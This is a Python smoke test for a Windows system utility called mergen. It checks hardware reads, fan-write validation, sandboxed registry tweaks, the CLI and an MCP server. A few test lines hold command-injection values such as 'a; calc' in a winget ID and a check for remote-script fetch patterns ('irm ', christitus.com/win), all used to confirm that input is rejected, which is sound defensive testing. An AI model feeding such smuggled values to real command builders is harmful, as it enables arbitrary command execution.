"""mergen uçtan uca testi. Gerçek tercihlere, kayıt defterine ve ağa dokunmaz; ekranda pencere açmaz.
Gerçek fan / güç / Windows ayarı yazımı bu testte ASLA yapılmaz.

Kullanım: python tests/smoke_test.py"""
import json
import os
import sys
import tempfile

TMP = tempfile.mkdtemp(prefix="mergen_test_")
os.environ["LOCALAPPDATA"] = TMP
os.environ["MERGEN_DATA_DIR"] = os.path.join(TMP, "mergen")
os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

try:
    sys.stdout.reconfigure(encoding="utf-8")
except Exception:
    pass

fails = []


def _raises(fn, exc=NotImplementedError):
    try:
        fn()
    except exc:
        return True
    return False


def check(name, cond):
    print(("  ok   " if cond else "  HATA ") + name)
    if not cond:
        fails.append(name)


import mergen  # noqa: E402
from mergen import config, i18n, theme as T  # noqa: E402
from mergen.config import prefs  # noqa: E402

print("çekirdek")
check("sürüm biçimi (ana.alt, ör. 1.1)", __import__("re").fullmatch(r"\d+\.\d+", mergen.__version__) is not None)
check("tercihler geçici klasörde", prefs.path.startswith(TMP))
prefs.set("last_page", "programs")
check("tercih diske yazılır", json.load(open(prefs.path, encoding="utf-8"))["last_page"] == "programs")
config.log_error("deneme satırı")
check("error.log yazılır", "deneme satırı" in open(config.ERROR_LOG, encoding="utf-8").read())
check("logo dosyaları", os.path.exists(config.asset("logo.png")) and os.path.exists(config.asset("logo.ico")))

print("dil")
tr, en = i18n._load("tr"), i18n._load("en")
check("tr / en anahtarları aynı", set(tr) == set(en) and len(tr) > 10)
check("Türkçe varsayılan", i18n.t("page_system") == "Sistem")
check("biçimlendirme", i18n.t("search_placeholder", page="X") == "X içinde ara")
check("bilinmeyen anahtar kendisi döner", i18n.t("yok_boyle_bir_sey") == "yok_boyle_bir_sey")

print("tema")
yz = os.path.join(ROOT, "..", "yazıt", "yazit", "theme.py")
if os.path.exists(yz):
    ns = {}
    src = open(yz, encoding="utf-8").read()
    start = src.index("ACCENTS = {")
    end = src.index("_LIGHT_LEGACY =")
    exec(src[start:end], ns)
    check("paletler birebir aynı: yazit",
          ns["ACCENTS"] == T.ACCENTS and ns["PALETTES"] == T.PALETTES and ns["VARIANTS"] == T.VARIANTS)
sync_src = os.path.join(ROOT, "..", "tamga", "sync", "tamga_sync.py")
if os.path.exists(sync_src):
    check("tamga_sync birebir kopya", open(sync_src, "rb").read()
          == open(os.path.join(ROOT, "mergen", "tamga_sync.py"), "rb").read())
for v in T.VARIANTS:
    prefs.data["theme"] = v
    check("stil sayfası: " + v, "#SideBar" in T.stylesheet() and "purple" not in T.stylesheet())
prefs.data["theme"] = "amoled"
check("eski koyu tema mica'ya düşer", T.current_variant() == "mica")
prefs.data["theme"] = "white"
check("eski açık tema mica_light'a düşer", T.current_variant() == "mica_light")
prefs.data["theme"] = "mica"
check("vurgu varsayılanı gri", T.accent() == "#c4c4c4")

print("sistem bilgisi (salt okunur, gerçek WMI)")
import time  # noqa: E402
from mergen.collect import fmt, report, system as S  # noqa: E402
prefs.data["language"] = "tr"
check("bayt biçimi", fmt.text(fmt.B(16 * 2 ** 30)) == "16 GB" and fmt.text(fmt.B(1310720)) == "1,25 MB"
      and fmt.text(fmt.B(512110190592)) == "477 GB")
check("sayı biçimi tr", fmt.text(fmt.N(47160, "mWh")) == "47.160 mWh" and fmt.text(fmt.N(86.56, "%", 1)) == "%86,6"
      and fmt.text(fmt.N(16.416, "V", 2)) == "16,42 V")
prefs.data["language"] = "en"
check("sayı biçimi en", fmt.text(fmt.N(47160, "mWh")) == "47,160 mWh" and fmt.text(fmt.N(86.56, "%", 1)) == "86.6%")
prefs.data["language"] = "tr"
check("boş değer —", fmt.text(None) == "—" and fmt.text(fmt.YES(True)) == "Evet")
check("WMI temizleme", S.wmi.clean("To Be Filled By O.E.M.") is None and S.wmi.clean("  ABRA  A5 ") == "ABRA A5")
check("ODM: Clevo / Monster", S._odm("Notebook", "ABRA A5 V17.2", "Notebook") == ("Monster Notebook", "Clevo"))
check("genel üretici adı tanınır", S.generic("Notebook") and S.generic("To Be Filled By O.E.M.") and not S.generic("Lenovo"))
check("taban saat işlemci adından", S._name_ghz("11th Gen Intel(R) Core(TM) i5-11400H @ 2.70GHz") == 2700.0
      and S._name_ghz("AMD Ryzen 7 5800H") is None)
_m = [{"DeviceLocator": "Controller0-ChannelA-DIMM0"}, {"DeviceLocator": "Controller1-ChannelA-DIMM0"}]
check("bellek: iki denetleyicinin A kanalı = A ve B", sorted(S._channel_letters(_m).values()) == ["A", "B"])
_m = [{"DeviceLocator": "ChannelA-DIMM0"}, {"DeviceLocator": "ChannelB-DIMM1"}, {"DeviceLocator": "DIMM A2"}]
check("bellek: yuva numarası", [S._slot_parts(x) for x in _m] == [((0, "A"), 1), ((0, "B"), 2), ((0, "A"), 2)])
from mergen.collect import usbinfo  # noqa: E402
check("USB hızı: V2 bayrakları", usbinfo.speed_text({"speed": 2, "flags": 1}) == (5000, "SuperSpeed")
      and usbinfo.speed_text({"speed": 3, "flags": 4})[0] == 10000 and usbinfo.speed_text({"speed": 1})[0] == 12
      and usbinfo.speed_text({}) is None)
check("USB sürümü", usbinfo.usb_version(0x0320) == "USB 3.2" and usbinfo.usb_version(0x0200) == "USB 2.0")
check("USB simgesi", S._usb_icon("x", set(), {"hub": True}) == "hub" and S._usb_icon("G Keyboard", set(), {}) == "keyboard"
      and S._usb_icon("NK mouse NANO dongle", {"Keyboard", "Mouse"}, {}) == "mouse"
      and S._usb_icon("?", {"DiskDrive"}, {}) == "usb_drive" and S._usb_icon("?", set(), {}) == "usb")
_sm = S._smbios()
check("SMBIOS tabloları okunur", not _sm or any(t == 0 for t, _, _ in _sm))
check("SMBIOS dizge dizini", S._sstr(["a", "b"], 2) == "b" and S._sstr(["a"], 0) == "" and S._sstr([], 3) == "")
t0 = time.time()
data = S.collect()
ids = [s["id"] for s in data["sections"]]
check(f"tüm bölümler toplanır ({time.time() - t0:.1f} sn)", ids == S.SECTIONS and time.time() - t0 < 60)
check("JSON'a yazılabilir", bool(json.dumps(data)))
gen = {r["k"]: r for r in data["sections"][0]["rows"]}
check("genel: bilgisayar adı + Windows", gen["lbl_computer_name"]["v"] and gen["lbl_windows"]["v"])
check("seri no kişisel işaretli", gen["lbl_serial"].get("s") is True)
errs = [s["id"] for s in data["sections"] if s["rows"] and s["rows"][0]["k"] == "lbl_error"]
check("hiçbir bölüm hata vermedi " + str(errs), not errs)
check("bilgisayar adı ekranda görünür, raporda çıkarılır", gen["lbl_computer_name"].get("s") == "r")
fake = {"sections": [{"id": "general", "rows": [fmt.row("lbl_serial", "GIZLI-SERI-123", True),
                                                fmt.row("lbl_computer_name", "GIZLI-PC", "r"),
                                                fmt.row("lbl_model", "ABRA")], "groups": []}]}
check("kopyala yalnızca ekranda gizlileri çıkarır", "GIZLI-PC" in report.section_text(
    report._strip(fake, only_hidden=True)["sections"][0], __import__("mergen.i18n").i18n.t))
from mergen.i18n import t as tr_  # noqa: E402
for kind in ("txt", "html", "json"):
    p = os.path.join(TMP, "rapor." + kind)
    report.write(p, kind, fake, tr_, strip=True)
    body = open(p, encoding="utf-8").read()
    check(f"rapor {kind}: kişisel bilgi çıkarılır", "GIZLI-SERI-123" not in body and "GIZLI-PC" not in body
          and "ABRA" in body)
report.write(p, "txt", fake, tr_, strip=False)
check("rapor: çıkarma kapalıysa yazılır", "GIZLI-SERI-123" in open(p, encoding="utf-8").read())

print("canlı ölçüm (salt okunur; hiçbir süreç sonlandırılmaz)")
from mergen.collect import ntproc, pdh, perf, procs  # noqa: E402
snap = ntproc.snapshot()
me = next((e for e in snap if e["pid"] == os.getpid()), None)
check("ntproc: tüm süreçler tek çağrıda", len(snap) > 20 and me is not None and me["threads"] > 0
      and me["ws_private"] > 0 and me["create"] > 1e9)
fake_arr = {
    "pid_100_luid_0x00000000_0x0000FBB6_phys_0_eng_0_engtype_3D": 30.0,
    "pid_200_luid_0x00000000_0x0000FBB6_phys_0_eng_0_engtype_3D": 25.0,
    "pid_200_luid_0x00000000_0x0000FBB6_phys_0_eng_3_engtype_VideoDecode": 40.0,
    "pid_300_luid_0x00000001_0x00000002_phys_0_eng_1_engtype_Copy": 5.0,
}
ad, per = pdh.gpu_engines(fake_arr)
check("GPU motoru: bağdaştırıcı = en meşgul motor", ad[0xFBB6]["util"] == 55.0 and ad[0xFBB6]["types"]["VideoDecode"] == 40)
check("GPU motoru: süreç başına en meşgul motor", per[200] == (40.0, "VideoDecode", 0xFBB6) and
      pdh.luid_of("luid_0x00000001_0x00000002_phys") == (1 << 32) | 2)
smp = perf.SystemSampler()
time.sleep(0.5)
s1 = smp.sample()
check("sistem örnekleyici", 0 <= s1["cpu"]["util"] <= 100 and s1["cpu"]["cores"] and s1["mem"]["total"] > 0
      and isinstance(s1["disks"], list) and isinstance(s1["gpus"], list))
smp.close()
ps = procs.ProcessSampler()
rows = ps.sample()
for _i in range(8):                           # exe yolları tur başına 0,25 sn bütçeyle dolar: kendi sürecimize sıra gelsin
    time.sleep(0.3)
    rows = ps.sample()
    mine = next((r for r in rows if r["pid"] == os.getpid()), None)
    if mine and mine["exe"]:
        break
check("süreç örnekleyici", len(rows) > 20 and mine is not None and mine["self"] and mine["exe"]
      and all(r["group"] in ("apps", "background", "windows") for r in rows) and all(r["pid"] != 0 for r in rows))

print("programlar ve sürücüler (salt okunur; hiçbir şey kaldırılmaz / değiştirilmez)")
from mergen.collect import drivers, paths, programs, services, startup  # noqa: E402
from mergen.collect import wmi as W  # noqa: E402
progs = programs.collect()
check("programlar okunur", len(progs) > 5 and all(p["name"] and p["id"] for p in progs))
check("Store adları çözülür", not any(p["name"].startswith(("ms-resource", "@{")) for p in progs))
check("başlangıç değeri: etkin = 02…", startup.approved_value(True) == bytes([2]) + bytes(11))
dv = startup.approved_value(False)
check("başlangıç değeri: devre dışı = 03 + FILETIME", len(dv) == 12 and dv[0] == 3 and dv[4:] != bytes(8))
check("komut satırı -> exe", startup.command_exe('"C:\\A B\\x.exe" --tray') == "C:\\A B\\x.exe"
      and startup.command_exe("C:\\Prog\\y.exe -m") == "C:\\Prog\\y.exe")
sr = os.environ.get("SystemRoot", r"C:\Windows")
check("servis yolu çözülür", services.service_exe(r"\SystemRoot\System32\drivers\x.sys") ==
      os.path.normpath(sr + r"\System32\drivers\x.sys") and
      services.service_exe(r"system32\drivers\y.sys") == os.path.normpath(os.path.join(sr, r"system32\drivers\y.sys")))
with W.com_thread():
    svcs = services.collect()
    drv = drivers.collect()
check("servisler okunur", len(svcs) > 50 and any(s["state"] == "running" for s in svcs))
check("başlangıç okunur", isinstance(startup.collect(svcs), list))
check("sürücüler okunur", len(drv) > 20 and any(d.get("sys") for d in drv))
pth = paths.collect()
check("yollar: PATH + bilinen klasörler", any(p["kind"] == "path" for p in pth) and
      any(p["kind"] == "known" and p["name"] == "kf_profile" for p in pth))
sz_root = os.path.join(TMP, "boyut")
os.makedirs(os.path.join(sz_root, "a", "b"))
for rel, n in (("a\\1.bin", 1000), ("a\\b\\2.bin", 500), ("3.bin", 7)):
    with open(os.path.join(sz_root, rel), "wb") as f:
        f.write(b"x" * n)
sz = {r["name"]: r for r in paths.folder_sizes(sz_root)}
check("klasör boyutu", sz["a"]["size"] == 1500 and sz["a"]["files"] == 2 and sz[None]["size"] == 7)

print("sensörler (yardımcı YÜKSELTİLMEDEN; görev oluşturulmaz, UAC açılmaz, fan/güç yazılmaz)")
import xml.etree.ElementTree as ET  # noqa: E402
from mergen import helper_client  # noqa: E402
x = ET.fromstring(helper_client.task_xml(r"C:\Program Files\mergen-helper\mergen-helper.exe",
                                          "S-1-5-21-1-2-3-1001").split("?>", 1)[1])
ns = {"t": "http://schemas.microsoft.com/windows/2004/02/mit/task"}
check("görev XML: en yüksek ayrıcalık, tetikleyicisiz, kullanıcıya yalnızca okuma+çalıştırma",
      x.find(".//t:RunLevel", ns).text == "HighestAvailable" and len(x.find("t:Triggers", ns)) == 0
      and "(A;;GRGX;;;S-1-5-21-1-2-3-1001)" in x.find(".//t:SecurityDescriptor", ns).text
      and x.find(".//t:Command", ns).text.startswith(helper_client.SECURE_DIR[:3]))
check("görev exe'si yalnızca yöneticinin yazabildiği yerde", helper_client.SECURE_EXE.lower().startswith(
    os.environ.get("ProgramFiles", r"C:\Program Files").lower()))

print("cihaz (gerçek yazma YOK: SetDCHU_Data / güç modu / güç planı yalnızca geçersiz değerle denenir)")
from mergen import vendors  # noqa: E402
from mergen.collect import power  # noqa: E402
from mergen.vendors import clevo  # noqa: E402
fake = bytearray(256)
fake[2:4] = (490).to_bytes(2, "big")
fake[4:6] = (683).to_bytes(2, "big")
fake[16], fake[18], fake[19], fake[21] = 186, 58, 145, 49
fans = clevo.parse_live(bytes(fake), 2)
check("Clevo canlı arabellek çözülür", fans == [{"name": "cpu", "rpm": 4401, "duty": 73, "temp": 58},
                                              {"name": "gpu", "rpm": 3157, "duty": 57, "temp": 49}])
check("Clevo: duran fan 0 dev/dk", clevo.rpm(0) == 0)
# Fan: gerçek yazma ASLA. Yazma yolları sahteyle değiştirilir; geçersiz değerler hiçbir yola ulaşmamalı.
_fw = []
_orig_fan = (clevo.vendor._fan_write, clevo.vendor._app_write, clevo.vendor._event)
clevo.vendor._fan_write = lambda sub, v: _fw.append(("dchu", sub, v)) or 1
clevo.vendor._app_write = lambda pg, off, v: _fw.append(("app", pg, off, v)) or 1
clevo.vendor._event = lambda text: _fw.append(("event", text)) or True
check("Clevo fan: geçersiz değerler hiç yazılmaz",
      _raises(lambda: clevo.vendor.set_fan(6), ValueError) and _raises(lambda: clevo.vendor.set_fan(5), ValueError)
      and _raises(lambda: clevo.vendor.set_fan(0, 101), ValueError)
      and _raises(lambda: clevo.vendor.set_fan(0, -1), ValueError) and not _fw)
check("Clevo fan paketi: alt komut üst baytta", clevo.fan_packet(1, 1) == bytes([1, 0, 0, 1])
      and clevo.fan_packet(14, 77) == bytes([77, 0, 0, 14])
      and _raises(lambda: clevo.fan_packet(2, 0), ValueError) and _raises(lambda: clevo.fan_packet(1, 6), ValueError)
      and _raises(lambda: clevo.fan_packet(14, 256), ValueError))
_plan = clevo.fan_plan(0, 30)
check("Clevo fan planı: ofset → mod → Control Center kaydı → OutLog",
      [k for k, _d, _c in _plan] == ["dchu", "dchu", "app", "app", "event"]
      and _plan[0][2] == (14, 76) and _plan[1][2] == (1, 0) and _plan[3][2] == (4, 7, 30)
      and _plan[-1][2] == "clevocc30^113^0" and [k for k, _d, _c in clevo.fan_plan(1)] == ["dchu", "app", "event"])
_caps_saved = clevo.vendor._caps
clevo.vendor._caps = {"write": ["fan"], "fans": 2}
clevo.vendor.set_fan(1)
check("Clevo fan: en yüksek kip sahte yollarda doğru sırayla", _fw == [("dchu", 1, 1), ("app", 4, 5, 1),
                                                                        ("event", "clevocc30^113^1")])
clevo.vendor._caps = {"write": [], "fans": 2}
_fw.clear()
check("Clevo fan: yetenek yoksa yazılmaz", _raises(lambda: clevo.vendor.set_fan(0), OSError) and not _fw)
clevo.vendor._caps = _caps_saved
clevo.vendor._fan_write, clevo.vendor._app_write, clevo.vendor._event = _orig_fan
check("Clevo sürücü komutu beyaz listesi", _raises(lambda: clevo.vendor._dchu_set(99, b"\0\0\0\0"), ValueError)
      and _raises(lambda: clevo.vendor._app_write(1, 1, 2), ValueError)
      and _raises(lambda: clevo.Clevo._event("clevocc30^999^1"), ValueError))
check("Clevo otomatik eğri çözülür", clevo.parse_curves(bytes(16) + bytes([40, 89, 60, 122, 80, 224, 100, 255]) +
                                                      bytes([40, 89, 0, 0, 0, 0, 0, 0]) + bytes(200), 2)
      == [[(40, 35), (60, 48), (80, 88), (100, 100)], [(40, 35)]])

# set_power_mode / set_keyboard gerçek yazma yapar: testte yalnızca geçersiz değerin yazmadan ÖNCE reddedildiği denetlenir
check("Clevo güç modu: geçersiz değer yazılmadan reddedilir", _raises(lambda: clevo.vendor.set_power_mode(99), ValueError)
      and _raises(lambda: clevo.vendor.set_power_mode(4), ValueError))
_kb_calls = []
_orig_kbw = clevo.vendor._kb_write
clevo.vendor._kb_write = lambda sub, v: _kb_calls.append((sub, v))
check("Clevo klavye: geçersiz değerler hiç yazılmaz",
      _raises(lambda: clevo.vendor.set_keyboard(), ValueError)
      and _raises(lambda: clevo.vendor.set_keyboard(brightness=300), ValueError)
      and _raises(lambda: clevo.vendor.set_keyboard(color="#12345"), ValueError)
      and _raises(lambda: clevo.vendor.set_keyboard(brightness=10, color="mavi"), ValueError) and not _kb_calls)
clevo.vendor._kb_write = _orig_kbw
check("Clevo klavye: renk BB RR GG", clevo.kb_color_value("#000064") == 0x640000
      and clevo.kb_color_value("ff8000") == 0x00FF80)
check("Clevo klavye: yalnızca beyaz listedeki alt komut", clevo.kb_packet(0xF4, 47) == bytes([47, 0, 0, 0xF4])
      and _raises(lambda: clevo.kb_packet(0xE0, 7), ValueError) and _raises(lambda: clevo.kb_packet(0x10, 1), ValueError))
_src = open(clevo.__file__, encoding="utf-8").read()
check("Clevo modülü SetDCHU_Data / WriteAppSettings'i yalnızca beyaz listeli tek yolda bağlar",
      _src.count(".SetDCHU_Data") == 1
      and ".SetDCHU_Data" in _src.split("def _dchu_set", 1)[1].split("def _kb_write", 1)[0]
      and _src.count(".WriteAppSettings") == 1
      and ".WriteAppSettings" in _src.split("def _app_write", 1)[1].split("def _integer", 1)[0]
      and "self._set(cmd, b, 4)" in _src and "SetDCHU_DataEx" not in _src)
_orig_dir = clevo.service_dir
clevo.service_dir = lambda: None
check("Clevo yoksa üretici modülü algılanmaz", vendors.detect_any() is None)
clevo.service_dir = _orig_dir
g = "ded574b5-45a0-4f42-8737-46345c09c238"
check("GUID gidiş-dönüş", str(power.GUID.of(g)) == g)
pw = power.collect()
check("güç planları okunur", pw["plans"] and pw["active"] in [p_[0] for p_ in pw["plans"]])
check("güç kaynağı okunur", set(pw["status"]) == {"ac", "battery", "saver"})
if vendors.detect_any() is not None:
    r = vendors.detect_any().read()
    check("Clevo okunur (bu makine)", r["fans"] and r["fans"][0]["rpm"] >= 0 and r["power_mode"] is not None)

print("Windows ayarları (WinUtil) — sahte kayıt kökü HKCU\\Software\\mergen-test, sahte UAC; gerçek ayar değişmez")
import winreg  # noqa: E402
from mergen.winutil import actions as wact, engine as wu  # noqa: E402


def _del_tree(root, sub):
    try:
        with winreg.OpenKey(root, sub, 0, winreg.KEY_ALL_ACCESS) as k:
            while True:
                try:
                    _del_tree(root, sub + "\\" + winreg.EnumKey(k, 0))
                except OSError:
                    break
        winreg.DeleteKey(root, sub)
    except FileNotFoundError:
        pass


all_tw = wu.tweaks()
check("WinUtil verisi yüklenir", len(all_tw) > 50 and wu.version() != "?")
check("hiçbir veri dosyası internetten okunmaz", "irm " not in open(wu.__file__, encoding="utf-8").read()
      and "christitus.com/win" not in open(wact.__file__, encoding="utf-8").read())
_planned = 0
for tw_ in all_tw:
    if tw_.action or tw_.blocked:
        continue
    try:
        wu.plan(tw_, option=tw_.combo_items[0] if tw_.combo_items else None)
        wu.state(tw_)
        _planned += 1
    except Exception as e:
        print("     plan hatası", tw_.id, e)
        _planned = -999
check("tüm ayarlar planlanır (salt okunur)", _planned > 50)
check("OneDrive kaldırma engelli", _raises(lambda: wu.apply(["WPFTweaksRemoveOneDrive"]), PermissionError))

TEST_KEY = "Software\\mergen-test"
_del_tree(winreg.HKEY_CURRENT_USER, TEST_KEY)
wu.redirect = TEST_KEY
_ran = []


def _fake_runner(script, result):
    _ran.append(script)
    with open(result, "w", encoding="utf-8") as f:
        json.dump([{"id": "x", "kind": "script", "what": "sahte", "ok": True, "error": None}], f)
    return True, 0


try:
    check("test kipinde gerçek UAC açılmaz", _raises(
        lambda: wu.execute([wu.Step("x", "raw", True, text="Write-Host 1")]), PermissionError))
    wu.elevated_runner = _fake_runner
    tw_ = next(t for t in all_tw if t.group == "essential" and t.registry and t.services and t.invoke)
    steps_ = wu.plan(tw_)
    check("planda kayıt + servis + betik adımı", {s.kind for s in steps_} >= {"reg", "svc", "script"})
    check("test kipinde yollar sahte köke gider",
          all(wu._real(*wu.split_path(s.path))[1].startswith(TEST_KEY) for s in steps_ if s.kind == "reg"))
    res_ = wu.apply([tw_.id], restore_point="mergen test")
    check("uygulama sonucu tamam", res_["ok"] and res_["elevated"])
    check("yükseltilmiş betik: geri yükleme noktası + adımlar",
          _ran and "Checkpoint-Computer" in _ran[-1] and "Invoke-MergenStep" in _ran[-1]
          and "Set-MergenService" in _ran[-1])
    r0 = tw_.registry[0]
    check("değer sahte köke yazılır", wu.same(wu.read_value(r0["Path"], r0["Name"])[1], r0["Value"], r0.get("Type")))
    check("geri alma kaydı yazılır (eski değer: yok)",
          wu.undo_records()[tw_.id]["registry"][0]["old"] is None)
    check("uygulanmış ayar durumu", all(wu.same(wu.read_value(r["Path"], r["Name"])[1], r["Value"], r.get("Type"))
                                        for r in tw_.registry))
    res_ = wu.undo([tw_.id])
    check("geri alma: değerler silinir", res_["ok"] and not any(wu.read_value(r["Path"], r["Name"])[0]
                                                                for r in tw_.registry))
    check("geri alma kaydı temizlenir", tw_.id not in wu.undo_records())
    tg = next(t for t in all_tw if t.kind == "toggle" and t.registry and not t.invoke)
    wu.apply([tg.id])
    check("anahtar açılır", wu.state(tg) is True)
    check("açık anahtar yeniden planlanmaz", wu.plan(tg) == [])
    wu.undo([tg.id])
    check("anahtar kapanır", wu.state(tg) is False or wu.state(tg) is None or tg.registry[0].get("DefaultState"))
    # CLI: --yes olmadan değişiklik yok
    from mergen.cli import NEEDS_YES, run as cli_run  # noqa: E402
    code_, out_ = cli_run(["tweaks", "apply", tw_.id])
    check("cli tweaks apply --yes olmadan yalnızca önizler", code_ == NEEDS_YES and "--yes" in out_
          and not wu.read_value(r0["Path"], r0["Name"])[0])
    code_, out_ = cli_run(["tweaks", "show", tw_.id, "--json"])
    check("cli tweaks show json", code_ == 0 and json.loads(out_)["id"] == tw_.id)
    # sağ tık menüsü düzenleyici (sahte kökte; klasik menü anahtarı gerçek HKCU'ya yazdığı için çağrılmaz)
    from mergen.winutil import contextmenu as cm  # noqa: E402
    items_ = cm.scan()
    check("sağ tık menüsü taranır", len(items_) > 5 and all(i["kind"] in ("verb", "handler", "known") for i in items_))
    it_ = next((i for i in items_ if i["kind"] == "handler" and i["enabled"]), None) or items_[0]
    st_ = cm.steps_for(it_, False)
    check("sağ tık öğesi kapatma adımı sahte köke gider", st_ and all(
        wu._real(*wu.split_path(x.path))[1].startswith(TEST_KEY) for x in st_ if x.kind == "reg"))
    res_ = cm.set_enabled([(it_, False)])
    check("sağ tık öğesi kapatılır (sahte kök)", res_["ok"])
    check("sağ tık öğesi geri açılır (sahte kök)", cm.set_enabled([(it_, True)])["ok"])
finally:
    wu.redirect = None
    wu.elevated_runner = None
    _del_tree(winreg.HKEY_CURRENT_USER, TEST_KEY)
check("sahte kök temizlendi", not wu.read_value("HKCU:\\" + TEST_KEY, "x")[0])
check("winget kimliği doğrulanır", _raises(lambda: wact.winget_cmd("install", "a; calc"), ValueError)
      and wact.winget_cmd("install", "Mozilla.Firefox")[1:4] == ["install", "--id", "Mozilla.Firefox"])
_ds = wact.dns_steps("Cloudflare", [{"index": 7, "name": "Wi-Fi"}])
check("DNS adımı", "-InterfaceIndex 7" in _ds[0].text and "'1.1.1.1'" in _ds[0].text)
check("DHCP adımı", "-ResetServerAddresses" in wact.dns_steps("DHCP", [{"index": 7, "name": "W"}])[0].text)
check("Ultimate kaldırma tüm planları silmez", "restoredefaultschemes" not in wact.ULTPERF_REMOVE)
check("Store paket adı doğrulanır", wact.remove_appx(["x; calc"])[0][1] is False)
check("güncelleme kipi okunur", wact.update_mode() in ("default", "security", "disabled"))

print("komut satırı + MCP (salt okunur)")
from mergen import mcp  # noqa: E402
code_, out_ = cli_run(["version"])
check("cli version", code_ == 0 and mergen.__version__ in out_)
code_, out_ = cli_run(["power", "--json"])
check("cli power json", code_ == 0 and "plans" in json.loads(out_))
code_, out_ = cli_run(["nope"])
check("cli bilinmeyen komut", code_ == 2)
code_, out_ = cli_run(["brightness", "50"])
check("cli parlaklık --yes olmadan değişmez", code_ == NEEDS_YES)
r_ = mcp.handle({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18"}})
check("mcp initialize", r_["result"]["serverInfo"]["name"] == "mergen")
r_ = mcp.handle({"jsonrpc": "2.0", "id": 2, "method": "tools/list"})
_tools = {x["name"]: x for x in r_["result"]["tools"]}
check("mcp araçları", len(_tools) >= 20 and _tools["kill_process"]["annotations"]["destructiveHint"])
r_ = mcp.handle({"jsonrpc": "2.0", "id": 3, "method": "tools/call",
                 "params": {"name": "set_brightness", "arguments": {"percent": 40}}})
check("mcp yazma aracı onaysız uygulamaz", "confirm=true" in r_["result"]["content"][0]["text"])
check("mcp bildirime cevap vermez", mcp.handle({"jsonrpc": "2.0", "method": "notifications/initialized"}) is None)

print("arayüz")
from PyQt6.QtWidgets import QApplication  # noqa: E402
app = QApplication(sys.argv)

# güvenlik ağı: sahte üreticiyle (gerçek fana hiç dokunmaz)
from mergen.vendors import fanguard  # noqa: E402


class _FakeFanVendor:
    name = "Sahte"

    def __init__(self):
        self.calls = []

    def set_fan(self, mode, offset=0):
        self.calls.append((mode, offset))

    def fan_plan(self, mode, offset=0):
        return clevo.Clevo.fan_plan(None, mode, offset)

    def read(self):
        return {"fans": []}


_fv = _FakeFanVendor()
_fg = fanguard.FanGuard(_fv)
_fg.tripped.disconnect(_fg._notify)       # testte Windows bildirimi gösterilmez
_fg.apply(0, 30)
check("güvenlik ağı: özel kipte işaret konur, izleme başlar", prefs.get("fan_override", {}).get("offset") == 30
      and _fg.timer.isActive() and _fg.active)
_hotd = {"fans": [{"temp": 93}, {"temp": 60}]}
check("güvenlik ağı: tek sıcak okuma yetmez", not _fg.check(_hotd) and not _fg.check({"fans": [{"temp": 70}]})
      and not _fg.check(_hotd) and not _fg.check(_hotd))
check("güvenlik ağı: 90 °C 3 okuma → otomatik", _fg.check(_hotd) and _fv.calls[-1] == (0, 0)
      and not _fg.active and not _fg.timer.isActive() and not prefs.get("fan_override"))
_fg.apply(1)
check("güvenlik ağı: en yüksek kipte otomatiğe düşürmez", not any(_fg.check(_hotd) for _ in range(5))
      and _fv.calls[-1] == (1, 0))
check("güvenlik ağı: kapanışta otomatiğe döner", _fg.restore() and _fv.calls[-1] == (0, 0)
      and not prefs.get("fan_override"))
check("güvenlik ağı: zaten otomatikse yazmaz", not _fg.restore() and len(_fv.calls) == 4)
_fg.timer.stop()
check("güvenlik ağı: önceki oturum işareti yoksa açılışta bir şey yapmaz", not fanguard.restore_stale())
from mergen import tamga_sync  # noqa: E402
from mergen.theme import theme  # noqa: E402
from mergen.window import MainWindow  # noqa: E402
theme.apply()
tamga_sync.install(prefs, theme)
prefs.set("network_tab", "nethist")      # İnternet: açılışta sınama yapmayan (ağa çıkmayan) alt sekme
prefs.set("fix_tab", "fxcode")           # Çözüm: açılışta denetim başlatmayan alt sekme
prefs.set("doctor_tab", "upgrade")       # Teşhis açılınca yalnızca hızlı, salt okunur alt sekme
w = MainWindow()
w.show()
app.processEvents()
check("son sekme hatırlanır", w.current == "programs")
keys = [c.key for c in w.page_classes]
check("sekmeler", keys[:12] == ["home", "system", "doctor", "security", "fix", "network", "programs", "devices", "desk",
                                 "sensors", "performance", "processes"] and "tweaks" in keys)
check("Cihaz sekmesi (Windows güç ayarları her bilgisayarda)", "device" in keys)
from mergen import nav as NAV  # noqa: E402
check("gezinme: her sayfa tek bir grupta", sorted(NAV.GROUP_OF) == sorted(keys) and len(w.group_nav) == 5)
for k in keys:
    w.show_page(k)
    app.processEvents()
    check("sekme açılır: " + k, w.stack.currentWidget() is w.pages[k] and w.nav[k].isChecked()
          and w.group_nav[NAV.GROUP_OF[k]].isChecked())
# gruplar, alt sekme satırı, Basit / Uzman
w.show_page("home")
check("tek sayfalı grupta sekme satırı gizli", w.subnav.isHidden())
w.show_group("trouble")
check("grup son açılan sayfasına döner", w.current == "health" and not w.subnav.isHidden()
      and all(w.nav[k].isVisibleTo(w) for k in ("doctor", "fix", "network", "health")))
w.set_ui_mode("simple")
w.show_group("hardware")
check("Basit görünüm sayfaları gizler", NAV.mode() == "simple" and not w.nav["sensors"].isVisibleTo(w)
      and not w.nav["devices"].isVisibleTo(w) and w.nav["system"].isVisibleTo(w))
w.open_page("tweaks", "dns")
check("Basit görünümde gizli sayfa paletten açılır", w.current == "tweaks" and w.nav["tweaks"].isVisibleTo(w)
      and w.pages["tweaks"].current == "dns")
w.set_ui_mode("expert")
w.show_group("hardware")
check("Uzman görünüm", NAV.mode() == "expert" and w.nav["sensors"].isVisibleTo(w) and w.nav["devices"].isVisibleTo(w))
# komut paleti
_pi = w.palette_items()
_tabs = {(i["key"], i["tab"]) for i in _pi if i["kind"] == "tab"}
check("palet: her sayfa ve alt sekme", {i["key"] for i in _pi if i["kind"] == "page"} == set(keys)
      and ("programs", "startup") in _tabs and ("tweaks", "context") in _tabs and ("fix", "fxsolve") in _tabs)
check("palet: anahtar sözcükler gerçek sekmeleri gösterir",
      all("/" not in k or tuple(k.split("/")) in _tabs for k in NAV.KEYWORDS) and all(k.split("/")[0] in keys
                                                                                     for k in NAV.KEYWORDS))
check("palet: yazıcı → Çözüm / Cihazlar", {(i["key"], i.get("tab")) for i in NAV.search(_pi, "yazıcı")}
      >= {("fix", "fxsolve"), ("desk", None)})
check("palet: wifi şifresi → ağ bilgisi", ("network", "netinfo") in
      {(i["key"], i.get("tab")) for i in NAV.search(_pi, "wifi şifre")})
